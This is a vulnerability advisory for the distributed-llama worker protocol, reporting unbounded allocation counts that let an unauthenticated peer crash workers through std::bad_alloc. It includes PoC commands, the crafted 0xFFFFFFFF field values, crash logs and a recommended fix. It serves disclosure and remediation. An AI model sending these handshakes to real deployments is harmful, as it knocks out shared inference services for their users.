# distributed-llama — unauthenticated worker protocol wire counts remain unbounded after #308, causing remote OOM termination (CWE-770)

**Date:** 2026-12-31
**Target:** b4rtaz/distributed-llama, `src/nn/nn-network.cpp` (`NnNetwork::serve`, `NnWorkerConfigReader::readNet`, `NnWorkerConfigReader::readNode`), current `main` at commit `a92737f02c45323155f7eb49cb638b3f8dab4b3e` (2026-12-25)
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** Reported upstream as issue #313 (2026-12-31). No upstream fix as of 2026-12-31. No CVE/GHSA assigned.

---

## 1. Summary

Commit `88e1cf3435a9` (fix for issue #308) added
`if (nSockets == 0 || nodeIndex >= nSockets)` to `NnNetwork::serve()`, which
stops the `nSockets = 0` NULL-pointer crash but imposes **no upper bound** on
any handshake or configuration count. An unauthenticated peer can send
`nSockets = 0xFFFFFFFF`, `hostLen = 0xFFFFFFFF`, or `nPipes = 0xFFFFFFFF` in
`readNet()` and terminate the worker via an uncaught `std::bad_alloc`.

## 2. Affected component

| Item | Value |
|---|---|
| Product | b4rtaz/distributed-llama |
| Component | `src/nn/nn-network.cpp`, `NnNetwork::serve()` (`:16-39`), `NnWorkerConfigReader::readNet()` (`:378-408`), `NnWorkerConfigReader::readNode()` (`:410-478`) |
| Entry point | `runWorkerApp()` → `NnNetwork::serve()` (`src/app.cpp:342`) |
| Default listener | `0.0.0.0:9990` (`src/app.cpp:53-54`) |
| Version | current `main` (commit `a92737f02c45`, 2026-12-25); applies to all commits after `88e1cf3435a9` |
| Authentication | none in the handshake |
| Impact | remote denial of service (worker termination / memory exhaustion) |
| CWE | CWE-770 (Allocation of Resources Without Limits or Throttling) |
| CVSS v3.1 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H = 7.5` (High) |

## 3. Root cause

```cpp
// src/nn/nn-network.cpp:16-39  NnNetwork::serve()
root->read(&nSockets, sizeof(nSockets));
root->read(&nodeIndex, sizeof(nodeIndex));
if (nSockets == 0 || nodeIndex >= nSockets)
    throw NnTransferSocketException(0, "Invalid worker handshake");
...
std::unique_ptr<NnNetwork> network(new NnNetwork(nSockets));
// NnNetwork(nSockets) constructs three vectors of length nSockets:
// std::vector<NnSocket> sockets(nSockets), sentBytes(nSockets), recvBytes(nSockets)
...
for (NnUint i = 0; i < nNodes; i++) {
    root->read(&hostLen, sizeof(hostLen));
    std::unique_ptr<char[]> host(new char[hostLen]);   // :36, no bound
    root->read(host.get(), hostLen);
    root->read(&ports[i], sizeof(ports[i]));
}
```

```cpp
// src/nn/nn-network.cpp:378-408  NnWorkerConfigReader::readNet()
network->read(ROOT_SOCKET_INDEX, &nPipes, sizeof(nPipes));
if (nPipes > 0) {
    config.pipes = new NnPipeConfig[nPipes]();         // :387, no bound
    config.nPipes = nPipes;
}
// :396-399 nPreSyncs is likewise unbounded
```

`NnWorkerConfigReader::readNode()` repeats the same pattern for `nBuffers`
(read at `:418`, allocated at `:423`), `nSegments` (`:419` → `:427`), `nSyncs`
(`:441` → `:446`), `nOps` (`:442` → `:457`), and `opConfig->configSize` (read at
`:465`, allocated at `:469`). Only wire strings (`readString`, `opName`) were
bounded by PR #295 to `MAX_WIRE_STRING = 4096`.

## 4. Proof of concept

`pocs/poc_worker_unbounded_alloc.py` provides three stages against a worker
started with a 256 MiB virtual-memory cap:

```sh
make -j8 dllama
(ulimit -v 262144; ./dllama worker --port 9990) &
python3 pocs/poc_worker_unbounded_alloc.py nsockets 127.0.0.1 9990
python3 pocs/poc_worker_unbounded_alloc.py hostlen  127.0.0.1 9990
python3 pocs/poc_worker_unbounded_alloc.py readnet  127.0.0.1 9990
```

1. `nSockets = 0xFFFFFFFF, nodeIndex = 0` (single 8-byte payload):

```text
⭕ The root node has connected
⭕ nNodes: -2
⭕ NodeIndex: 0
🚨 Critical error: std::bad_alloc
```

2. `nSockets = 2, nodeIndex = 0, hostLen = 0xFFFFFFFF` (single 12-byte payload):

```text
⭕ nNodes: 1
⭕ NodeIndex: 0
⭕ Socket[0]: accepted root node
⭕ Network is closed
🚨 Critical error: std::bad_alloc
```

3. Complete a minimal two-node handshake with a fake peer worker, then send
   ACK, `nBatches = 1, nNodes = 1`, `nPipes = 0xFFFFFFFF` to `readNet()`:

```text
fake_worker got workerIndex: 0
⭕ Network is initialized
⭕ Network is closed
🚨 Critical error: std::bad_alloc
worker alive: False
```

Logs: `evidence/worker_nsockets.log`, `evidence/worker_hostlen.log`,
`evidence/worker_readnet.log`. `app.cpp` catches `std::bad_alloc` in
`runWorkerApp()` and prints `🚨 Critical error: std::bad_alloc`; the worker
exits and enters reconnect/retry rather than remaining available.

## 5. Impact

Any unauthenticated host able to reach the worker port can repeatedly terminate
a worker with 8-12 bytes (handshake stages) or a short fake-root handshake
(configuration stages). In a distributed deployment, the root node cannot
proceed until the worker is restarted, interrupting all inference requests
sharing that worker. No credentials, model files, or user interaction are
required.

## 6. Fix

Define explicit protocol upper bounds (e.g. `MAX_WORKERS = 256`, reuse
`MAX_WIRE_STRING` or a dedicated `MAX_HOST_LEN` for `hostLen`, and cap
configuration array counts / `configSize` against the model's actual pipe/op
budget), validate all wire counts immediately after reading them and before any
`new[]` or `std::vector` construction, and handle `std::bad_alloc` cleanly per
connection rather than tearing down the worker.

## 7. Dedup / disclosure notes

* Issue #308 (advisory `35_distributed_llama_nsockets_null_write`) covered only
  `nSockets = 0` ending in a NULL write and was fixed by `88e1cf3435a9`. The
  missing upper bounds reported here are a distinct root cause on distinct
  fields; the #308 report's fix section already recommended bounding `hostLen`,
  which was not implemented.
* GitHub issue search (`security`, `vulnerability`, `crash`, `overflow`) found
  no prior report of unbounded allocation in `serve()` / `readNet()` /
  `readNode()`. PR #295 bounds wire strings only.
* Upstream issue: https://github.com/b4rtaz/distributed-llama/issues/313
